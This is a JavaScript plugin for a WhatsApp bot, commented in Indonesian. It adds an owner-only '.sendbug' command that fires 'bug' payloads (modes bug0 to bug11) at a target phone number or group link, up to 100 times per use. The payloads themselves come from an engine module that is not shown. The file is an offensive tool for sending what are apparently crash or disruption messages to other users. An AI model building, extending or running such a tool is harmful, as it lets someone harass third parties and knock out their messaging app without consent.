/**
 * VEA — /sendbug  (alias: /bug)
 *
 * Kirim payload bug WhatsApp ke nomor/grup target.
 * Mode: bug0..bug11 (lihat .bugmenu untuk daftar).
 *
 *   .sendbug <target> <mode> [jumlah]
 *   .sendbug 628123456789 bug5 5
 *   .sendbug https://chat.whatsapp.com/XXXX bug7
 *
 * Target bisa nomor, JID, atau link grup. Default jumlah = 1.
 */
import { createRequire } from "module";

const require = createRequire(import.meta.url);
const engine = require("../../lib/umbrella/engine.cjs");

const pluginConfig = {
  name: "sendbug",
  alias: ["bug"],
  category: "umbrella",
  description: "Kirim payload bug WA (bug0-bug11)",
  usage: ".sendbug <target> <mode> [jumlah]",
  examples: [".sendbug 628123456789 bug5 5", ".sendbug 628123456789 bug10"],
  permission: "owner",
  cooldown: 15,
  isEnabled: true,
};

const MODE_LIST = Object.keys(engine.BUG_MODES)
  .map((k) => `${k}: ${engine.BUG_MODES[k].label}`)
  .join("\n");

async function handler(m, ctx) {
  const [target, mode, amountRaw] = m.args || [];

  if (!target || !mode) {
    return m.reply(
      `🐞 *SENDBUG*\n\n` +
        `> Format: \`${m.prefix}${m.command} <target> <mode> [jumlah]\`\n\n` +
        `*Mode:*\n${MODE_LIST}\n\n` +
        `> Contoh: \`${m.prefix}${m.command} 628123456789 bug5 5\``,
    );
  }

  const modeKey = String(mode).toLowerCase();
  if (!engine.BUG_MODES[modeKey]) {
    return m.reply(`❌ Mode tidak dikenal: \`${mode}\`\n\nGunakan: ${Object.keys(engine.BUG_MODES).join(", ")}`);
  }

  const amount = Math.min(Math.max(parseInt(amountRaw, 10) || 1, 1), 100);
  const label = engine.BUG_MODES[modeKey].label;

  await m.reply(
    `⏳ *Mengirim ${modeKey} (${label})*\n` +
      `> Target: ${target}\n` +
      `> Jumlah: ${amount}x`,
  );

  const res = await engine.sendBug(ctx.sock, target, modeKey, amount);

  if (res.error) {
    return m.reply(`❌ Gagal: ${res.error}`);
  }

  const ids = Array.isArray(res.ids) ? res.ids : [];
  const idLines = ids.length
    ? `\n\n🆔 *ID (untuk .unsend):*\n${ids.map((id) => `> \`${id}\``).join("\n")}`
    : "";

  return m.reply(
    `✅ *Selesai*\n\n` +
      `• Mode: ${modeKey} (${label})\n` +
      `• Target: ${target}\n` +
      `• Berhasil: ${res.ok}/${res.total}\n` +
      `• Gagal: ${res.fail}` +
      idLines +
      (ids.length ? `\n\n> Hapus: \`${m.prefix}unsend ${ids[0]}\`` : ""),
  );
}

export { pluginConfig as config, handler };
